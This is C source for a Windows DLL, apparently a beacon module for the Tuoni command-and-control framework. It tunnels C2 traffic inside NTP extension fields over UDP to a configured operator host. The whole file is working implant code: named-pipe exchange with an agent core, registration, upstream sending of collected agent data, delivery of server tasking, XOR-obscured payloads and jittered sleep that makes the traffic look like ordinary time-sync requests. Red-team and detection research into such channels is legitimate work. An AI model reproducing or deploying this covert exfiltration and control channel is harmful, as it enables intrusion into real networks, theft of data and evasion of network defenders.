/*
 * NTP beacon for Windows (pure C, no C++ runtime).
 * Communicates with the Tuoni agent core via named pipe IPC.
 * Tunnels C2 traffic inside NTP extension fields over UDP.
 */
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <stdint.h>

#pragma comment(lib, "ws2_32.lib")

/* ── Constants ───────────────────────────────────────────────── */

#define NTP_HEADER_SIZE   48
#define EXT_TYPE_NTS      0x0304
#define SESSION_TOKEN_LEN 4
#define MAX_FRAME         (64 * 1024)
#define MAX_EXT_PAYLOAD   (MAX_FRAME - 128)

#define MSG_REGISTER   0x00
#define MSG_DATA_UP    0x01
#define MSG_DATA_DOWN  0x02
#define MSG_HEARTBEAT  0x03
#define MSG_ACK        0x04

/* Pipe TLV types (matching CommunicationNamedPipes protocol) */
#define TLV_IS_REQUEST    0x01
#define TLV_SEQUENCE      0x02
#define TLV_DATA          0x04
#define TLV_METADATA_REQ  0x21
#define TLV_RESULT_REQ    0x22
#define TLV_SERVER_DATA   0x23
#define TLV_PARENT_FLAG   0x80

/* ── Helpers ─────────────────────────────────────────────────── */

static void my_memcpy(void *dst, const void *src, size_t n) {
    uint8_t *d = (uint8_t*)dst;
    const uint8_t *s = (const uint8_t*)src;
    while (n--) *d++ = *s++;
}

static void my_memset(void *dst, int c, size_t n) {
    uint8_t *d = (uint8_t*)dst;
    while (n--) *d++ = (uint8_t)c;
}

static int my_memcmp(const void *a, const void *b, size_t n) {
    const uint8_t *p = (const uint8_t*)a, *q = (const uint8_t*)b;
    while (n--) { if (*p != *q) return *p - *q; p++; q++; }
    return 0;
}

static size_t my_strlen(const char *s) {
    size_t n = 0;
    while (*s++) n++;
    return n;
}

/* ── SHA-256 ─────────────────────────────────────────────────── */

static const uint32_t sha_k[64] = {
    0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
    0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
    0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
    0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
    0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
    0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
    0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
    0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2
};

#define RR(x,n) (((x)>>(n))|((x)<<(32-(n))))

static void sha256(const uint8_t *data, size_t len, uint8_t out[32]) {
    uint32_t h[8] = {0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,
                     0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19};
    size_t pad_len = ((len + 8) / 64 + 1) * 64;
    uint8_t *msg = (uint8_t*)VirtualAlloc(0, pad_len, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
    if (!msg) return;
    my_memset(msg, 0, pad_len);
    my_memcpy(msg, data, len);
    msg[len] = 0x80;
    uint64_t bits = (uint64_t)len * 8;
    int i; for (i = 0; i < 8; i++) msg[pad_len-1-i] = (uint8_t)(bits >> (i*8));
    size_t off;
    for (off = 0; off < pad_len; off += 64) {
        uint32_t w[64];
        for (i = 0; i < 16; i++)
            w[i] = ((uint32_t)msg[off+i*4]<<24)|((uint32_t)msg[off+i*4+1]<<16)|
                    ((uint32_t)msg[off+i*4+2]<<8)|msg[off+i*4+3];
        for (i = 16; i < 64; i++) {
            uint32_t s0 = RR(w[i-15],7)^RR(w[i-15],18)^(w[i-15]>>3);
            uint32_t s1 = RR(w[i-2],17)^RR(w[i-2],19)^(w[i-2]>>10);
            w[i] = w[i-16]+s0+w[i-7]+s1;
        }
        uint32_t a=h[0],b=h[1],c=h[2],d=h[3],e=h[4],f=h[5],g=h[6],hh=h[7];
        for (i = 0; i < 64; i++) {
            uint32_t S1=RR(e,6)^RR(e,11)^RR(e,25);
            uint32_t ch=(e&f)^((~e)&g);
            uint32_t t1=hh+S1+ch+sha_k[i]+w[i];
            uint32_t S0=RR(a,2)^RR(a,13)^RR(a,22);
            uint32_t maj=(a&b)^(a&c)^(b&c);
            uint32_t t2=S0+maj;
            hh=g;g=f;f=e;e=d+t1;d=c;c=b;b=a;a=t1+t2;
        }
        h[0]+=a;h[1]+=b;h[2]+=c;h[3]+=d;h[4]+=e;h[5]+=f;h[6]+=g;h[7]+=hh;
    }
    VirtualFree(msg, 0, MEM_RELEASE);
    for (i = 0; i < 8; i++) {
        out[i*4]=(h[i]>>24)&0xff; out[i*4+1]=(h[i]>>16)&0xff;
        out[i*4+2]=(h[i]>>8)&0xff; out[i*4+3]=h[i]&0xff;
    }
}

/* ── Crypto ──────────────────────────────────────────────────── */

static void derive_key(const uint8_t *psk, uint32_t psk_len, uint32_t token, uint8_t key[32]) {
    uint8_t *buf = (uint8_t*)VirtualAlloc(0, psk_len+4, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
    if (!buf) return;
    my_memcpy(buf, psk, psk_len);
    buf[psk_len]   = token & 0xff;
    buf[psk_len+1] = (token>>8) & 0xff;
    buf[psk_len+2] = (token>>16) & 0xff;
    buf[psk_len+3] = (token>>24) & 0xff;
    sha256(buf, psk_len+4, key);
    VirtualFree(buf, 0, MEM_RELEASE);
}

static void xor_crypt(uint8_t *data, size_t len, const uint8_t key[32]) {
    size_t i; for (i = 0; i < len; i++) data[i] ^= key[i % 32];
}

/* ── Config ──────────────────────────────────────────────────── */

typedef struct {
    char host[256];
    int port;
    uint8_t psk[64];
    uint32_t psk_len;
    int sleep_ms;
    int sleep_random_ms;
} ntp_config_t;

static void parse_config(const uint8_t *cfg, uint32_t cfg_len, ntp_config_t *out) {
    my_memset(out, 0, sizeof(*out));
    out->port = 8123;
    out->sleep_ms = 5000;
    out->sleep_random_ms = 5000;

    static const char marker[] = "NTPCFG\0\0";
    uint32_t pos = 0;
    int found = 0;
    uint32_t i;
    for (i = 0; i + 8 <= cfg_len; i++) {
        if (my_memcmp(cfg + i, marker, 8) == 0) { pos = i + 8; found = 1; break; }
    }
    if (!found || pos + 5 > cfg_len) return;
    pos++; /* skip parent type byte */
    uint32_t plen;
    my_memcpy(&plen, cfg + pos, 4); pos += 4;
    uint32_t end = pos + plen;
    if (end > cfg_len) end = cfg_len;
    while (pos + 5 <= end) {
        uint8_t t = cfg[pos++];
        uint32_t l;
        my_memcpy(&l, cfg + pos, 4); pos += 4;
        if (pos + l > end) break;
        switch (t) {
            case 0x01:
                if (l < sizeof(out->host)) { my_memcpy(out->host, cfg+pos, l); out->host[l] = 0; }
                break;
            case 0x02:
                if (l == 4) my_memcpy(&out->port, cfg+pos, 4);
                break;
            case 0x03:
                if (l <= sizeof(out->psk)) { my_memcpy(out->psk, cfg+pos, l); out->psk_len = l; }
                break;
            case 0x04:
                if (l == 4) my_memcpy(&out->sleep_ms, cfg+pos, 4);
                break;
            case 0x05:
                if (l == 4) my_memcpy(&out->sleep_random_ms, cfg+pos, 4);
                break;
        }
        pos += l;
    }
}

/* ── NTP ─────────────────────────────────────────────────────── */

static uint64_t current_ntp_timestamp(void) {
    FILETIME ft;
    ULARGE_INTEGER uli;
    GetSystemTimeAsFileTime(&ft);
    uli.LowPart = ft.dwLowDateTime;
    uli.HighPart = ft.dwHighDateTime;
    uint64_t epoch1900 = uli.QuadPart - 94354848000000000ULL;
    uint64_t sec = epoch1900 / 10000000ULL;
    uint64_t frac = (uint64_t)((double)(epoch1900 % 10000000ULL) / 10000000.0 * 4294967296.0);
    return (sec << 32) | (frac & 0xFFFFFFFFULL);
}

static void build_ntp_header(uint8_t buf[NTP_HEADER_SIZE]) {
    int i;
    my_memset(buf, 0, NTP_HEADER_SIZE);
    buf[0] = (0 << 6) | (4 << 3) | 3; /* LI=0, VN=4, Mode=3 (client) */
    buf[2] = 6;      /* poll interval */
    buf[3] = 0xEC;   /* precision -20 */
    uint64_t ts = current_ntp_timestamp();
    for (i = 0; i < 8; i++) buf[40+i] = (ts >> (56 - i*8)) & 0xff;
}

/* ── Pipe IPC ────────────────────────────────────────────────── */

typedef struct {
    HANDLE pipe;
    int seq;
} pipe_ctx_t;

static int pipe_read_exact(HANDLE h, uint8_t *buf, uint32_t count) {
    uint32_t total = 0;
    while (total < count) {
        DWORD nr = 0;
        if (!ReadFile(h, buf+total, count-total, &nr, NULL)) return -1;
        if (nr == 0) return -1;
        total += nr;
    }
    return 0;
}

static int pipe_read_msg(HANDLE h, uint8_t **out, uint32_t *out_len) {
    uint32_t len = 0;
    if (pipe_read_exact(h, (uint8_t*)&len, 4) != 0) return -1;
    if (len == 0 || len > MAX_FRAME) { *out = NULL; *out_len = 0; return len == 0 ? 0 : -1; }
    uint8_t *buf = (uint8_t*)VirtualAlloc(0, len, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
    if (!buf) return -1;
    if (pipe_read_exact(h, buf, len) != 0) { VirtualFree(buf, 0, MEM_RELEASE); return -1; }
    *out = buf; *out_len = len;
    return 0;
}

static int pipe_write_msg(HANDLE h, const uint8_t *data, uint32_t len) {
    DWORD nw = 0;
    if (!WriteFile(h, &len, 4, &nw, NULL) || nw != 4) return -1;
    if (len > 0) {
        uint32_t total = 0;
        while (total < len) {
            nw = 0;
            if (!WriteFile(h, data+total, len-total, &nw, NULL) || nw == 0) return -1;
            total += nw;
        }
    }
    return 0;
}

/* TLV helpers */
static uint32_t tlv_write(uint8_t *buf, uint8_t type, const void *data, uint32_t dlen) {
    buf[0] = type;
    my_memcpy(buf+1, &dlen, 4);
    if (data && dlen > 0) my_memcpy(buf+5, data, dlen);
    return 5 + dlen;
}

static uint32_t tlv_write_parent(uint8_t *buf, uint8_t type, const uint8_t *children, uint32_t clen) {
    buf[0] = type | TLV_PARENT_FLAG;
    my_memcpy(buf+1, &clen, 4);
    if (children && clen > 0) my_memcpy(buf+5, children, clen);
    return 5 + clen;
}

static int tlv_find_child(const uint8_t *data, uint32_t dlen, uint8_t type,
                           const uint8_t **out, uint32_t *olen) {
    uint32_t off = 0;
    if (dlen > 5 && (data[0] & TLV_PARENT_FLAG)) {
        uint32_t plen; my_memcpy(&plen, data+1, 4);
        if (plen + 5 <= dlen) { data += 5; dlen = plen; }
    }
    while (off + 5 <= dlen) {
        uint8_t t = data[off];
        uint32_t l; my_memcpy(&l, data+off+1, 4);
        if (off + 5 + l > dlen) break;
        if ((t & 0x7f) == type) { *out = data+off+5; *olen = l; return 0; }
        off += 5 + l;
    }
    return -1;
}

/* Request metadata from agent core */
static int pipe_get_metadata(pipe_ctx_t *ctx, uint8_t **out, uint32_t *olen) {
    uint8_t children[64], msg[128];
    uint32_t off = 0;
    uint8_t yes = 0x01;
    off += tlv_write(children+off, TLV_IS_REQUEST, &yes, 1);
    off += tlv_write(children+off, TLV_SEQUENCE, &ctx->seq, 4);
    uint32_t mlen = tlv_write_parent(msg, TLV_METADATA_REQ, children, off);
    if (pipe_write_msg(ctx->pipe, msg, mlen) != 0) return -1;
    ctx->seq++;
    uint8_t *resp = NULL; uint32_t rlen = 0;
    if (pipe_read_msg(ctx->pipe, &resp, &rlen) != 0) return -1;
    const uint8_t *dp = NULL; uint32_t dl = 0;
    if (tlv_find_child(resp, rlen, TLV_DATA, &dp, &dl) == 0 && dl > 0) {
        *out = (uint8_t*)VirtualAlloc(0, dl, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
        if (*out) { my_memcpy(*out, dp, dl); *olen = dl; }
        else { *olen = 0; }
    } else { *out = NULL; *olen = 0; }
    VirtualFree(resp, 0, MEM_RELEASE);
    return 0;
}

/* Request queued data to send */
static int pipe_get_data(pipe_ctx_t *ctx, uint8_t **out, uint32_t *olen) {
    uint8_t children[64], msg[128];
    uint32_t off = 0;
    uint8_t yes = 0x01;
    off += tlv_write(children+off, TLV_IS_REQUEST, &yes, 1);
    off += tlv_write(children+off, TLV_SEQUENCE, &ctx->seq, 4);
    uint32_t mlen = tlv_write_parent(msg, TLV_RESULT_REQ, children, off);
    if (pipe_write_msg(ctx->pipe, msg, mlen) != 0) return -1;
    ctx->seq++;
    uint8_t *resp = NULL; uint32_t rlen = 0;
    if (pipe_read_msg(ctx->pipe, &resp, &rlen) != 0) return -1;
    const uint8_t *dp = NULL; uint32_t dl = 0;
    if (tlv_find_child(resp, rlen, TLV_DATA, &dp, &dl) == 0 && dl > 0) {
        *out = (uint8_t*)VirtualAlloc(0, dl, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
        if (*out) { my_memcpy(*out, dp, dl); *olen = dl; }
        else { *olen = 0; }
    } else { *out = NULL; *olen = 0; }
    VirtualFree(resp, 0, MEM_RELEASE);
    return 0;
}

/* Deliver server data to agent core */
static int pipe_put_data(pipe_ctx_t *ctx, const uint8_t *data, uint32_t len) {
    uint32_t msize = 5 + len;
    uint8_t *msg = (uint8_t*)VirtualAlloc(0, msize, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
    if (!msg) return -1;
    msg[0] = TLV_SERVER_DATA;
    my_memcpy(msg+1, &len, 4);
    if (len > 0) my_memcpy(msg+5, data, len);
    int r = pipe_write_msg(ctx->pipe, msg, msize);
    VirtualFree(msg, 0, MEM_RELEASE);
    return r;
}

/* ── Main loop ───────────────────────────────────────────────── */

static void ntp_loop(pipe_ctx_t *pctx, ntp_config_t *cfg) {
    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2,2), &wsa) != 0) return;

    SOCKET sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock == INVALID_SOCKET) { WSACleanup(); return; }

    struct sockaddr_in srv;
    my_memset(&srv, 0, sizeof(srv));
    srv.sin_family = AF_INET;
    srv.sin_port = htons((u_short)cfg->port);
    inet_pton(AF_INET, cfg->host, &srv.sin_addr);

    DWORD timeout = 10000;
    setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, (const char*)&timeout, sizeof(timeout));

    srand(GetTickCount() ^ GetCurrentProcessId());
    uint32_t session_token = (uint32_t)rand();
    int registered = 0;

    while (1) {
        uint8_t *metadata = NULL; uint32_t meta_len = 0;
        if (pipe_get_metadata(pctx, &metadata, &meta_len) != 0 || !metadata) break;

        uint8_t *data_out = NULL; uint32_t data_out_len = 0;
        pipe_get_data(pctx, &data_out, &data_out_len);

        /* Build NTP extension payload */
        uint8_t *payload = NULL;
        uint32_t payload_len = 0;
        uint8_t msg_type;

        if (!registered) {
            msg_type = MSG_REGISTER;
            payload = metadata; payload_len = meta_len;
        } else if (data_out && data_out_len > 0) {
            msg_type = MSG_DATA_UP;
            payload_len = 4 + meta_len + data_out_len;
            payload = (uint8_t*)VirtualAlloc(0, payload_len, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
            if (payload) {
                my_memcpy(payload, &meta_len, 4);
                my_memcpy(payload+4, metadata, meta_len);
                my_memcpy(payload+4+meta_len, data_out, data_out_len);
            }
        } else {
            msg_type = MSG_HEARTBEAT;
            payload = NULL; payload_len = 0;
        }

        /* Encrypt payload */
        uint8_t *encrypted = NULL;
        uint32_t enc_len = 0;
        if (payload && payload_len > 0) {
            encrypted = (uint8_t*)VirtualAlloc(0, payload_len, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
            if (encrypted) {
                my_memcpy(encrypted, payload, payload_len);
                uint8_t key[32];
                derive_key(cfg->psk, cfg->psk_len, session_token, key);
                xor_crypt(encrypted, payload_len, key);
                enc_len = payload_len;
            }
        }

        /* Build extension field */
        int content_len = SESSION_TOKEN_LEN + 1 + enc_len;
        int padded = (content_len + 4 + 3) & ~3;
        if (padded < 28) padded = 28;

        uint8_t *ext = (uint8_t*)VirtualAlloc(0, padded, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
        if (ext) {
            my_memset(ext, 0, padded);
            ext[0] = (EXT_TYPE_NTS >> 8) & 0xff;
            ext[1] = EXT_TYPE_NTS & 0xff;
            ext[2] = (padded >> 8) & 0xff;
            ext[3] = padded & 0xff;
            ext[4] = session_token & 0xff;
            ext[5] = (session_token >> 8) & 0xff;
            ext[6] = (session_token >> 16) & 0xff;
            ext[7] = (session_token >> 24) & 0xff;
            ext[8] = msg_type;
            if (encrypted && enc_len > 0) my_memcpy(ext+9, encrypted, enc_len);

            /* Build NTP packet */
            uint32_t pkt_len = NTP_HEADER_SIZE + padded;
            uint8_t *pkt = (uint8_t*)VirtualAlloc(0, pkt_len, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
            if (pkt) {
                build_ntp_header(pkt);
                my_memcpy(pkt + NTP_HEADER_SIZE, ext, padded);

                sendto(sock, (const char*)pkt, pkt_len, 0,
                       (struct sockaddr*)&srv, sizeof(srv));

                /* Receive response */
                uint8_t recv_buf[2048];
                struct sockaddr_in from;
                int from_len = sizeof(from);
                int received = recvfrom(sock, (char*)recv_buf, sizeof(recv_buf), 0,
                                        (struct sockaddr*)&from, &from_len);

                if (received > NTP_HEADER_SIZE + 9) {
                    uint8_t *rext = recv_buf + NTP_HEADER_SIZE;
                    int rext_len = received - NTP_HEADER_SIZE;
                    uint16_t etype = ((uint16_t)rext[0] << 8) | rext[1];
                    uint16_t flen = ((uint16_t)rext[2] << 8) | rext[3];
                    if (etype == EXT_TYPE_NTS && flen >= 9 && flen <= rext_len) {
                        uint8_t rtype = rext[8];
                        int rplen = flen - 9;
                        if (rplen > 0) {
                            uint8_t *rpayload = (uint8_t*)VirtualAlloc(0, rplen,
                                MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
                            if (rpayload) {
                                my_memcpy(rpayload, rext+9, rplen);
                                uint8_t rkey[32];
                                derive_key(cfg->psk, cfg->psk_len, session_token, rkey);
                                xor_crypt(rpayload, rplen, rkey);
                                if (rtype == MSG_ACK) {
                                    if (!registered) registered = 1;
                                } else if (rtype == MSG_DATA_DOWN && rplen > 0) {
                                    if (!registered) registered = 1;
                                    pipe_put_data(pctx, rpayload, rplen);
                                }
                                VirtualFree(rpayload, 0, MEM_RELEASE);
                            }
                        } else if (rtype == MSG_ACK) {
                            if (!registered) registered = 1;
                        }
                    }
                }
                VirtualFree(pkt, 0, MEM_RELEASE);
            }
            VirtualFree(ext, 0, MEM_RELEASE);
        }

        if (encrypted) VirtualFree(encrypted, 0, MEM_RELEASE);
        if (msg_type == MSG_DATA_UP && payload) VirtualFree(payload, 0, MEM_RELEASE);
        if (metadata) VirtualFree(metadata, 0, MEM_RELEASE);
        if (data_out) VirtualFree(data_out, 0, MEM_RELEASE);

        int sleep_ms = cfg->sleep_ms;
        if (cfg->sleep_random_ms > 0) sleep_ms += rand() % cfg->sleep_random_ms;
        Sleep(sleep_ms);
    }

    closesocket(sock);
    WSACleanup();
}

/* ── Entry point ─────────────────────────────────────────────── */

__declspec(dllexport) void __cdecl start(const char *pipeName) {
    if (!pipeName || !*pipeName) return;

    char path[512];
    const char prefix[] = "\\\\.\\pipe\\";
    size_t plen = sizeof(prefix) - 1;
    size_t nlen = my_strlen(pipeName);
    if (plen + nlen >= sizeof(path)) return;
    my_memcpy(path, prefix, plen);
    my_memcpy(path + plen, pipeName, nlen);
    path[plen + nlen] = '\0';

    HANDLE pipe = CreateFileA(path, GENERIC_READ | GENERIC_WRITE,
                              0, NULL, OPEN_EXISTING, 0, NULL);
    if (pipe == INVALID_HANDLE_VALUE) return;

    DWORD mode = PIPE_READMODE_BYTE;
    SetNamedPipeHandleState(pipe, &mode, NULL, NULL);

    /* Read initial configuration */
    uint8_t *config_data = NULL;
    uint32_t config_len = 0;
    if (pipe_read_msg(pipe, &config_data, &config_len) != 0) {
        CloseHandle(pipe);
        return;
    }

    ntp_config_t config;
    parse_config(config_data, config_len, &config);
    if (config_data) VirtualFree(config_data, 0, MEM_RELEASE);

    if (config.host[0] == 0 || config.psk_len == 0) {
        CloseHandle(pipe);
        return;
    }

    pipe_ctx_t ctx;
    ctx.pipe = pipe;
    ctx.seq = 1;

    ntp_loop(&ctx, &config);

    CloseHandle(pipe);
}

BOOL WINAPI DllMain(HINSTANCE hDll, DWORD reason, LPVOID reserved) {
    (void)hDll; (void)reason; (void)reserved;
    return TRUE;
}

/* Entry point for DLL when compiled without CRT startup */
BOOL WINAPI DllMainCRTStartup(HINSTANCE hDll, DWORD reason, LPVOID reserved) {
    return DllMain(hDll, reason, reserved);
}
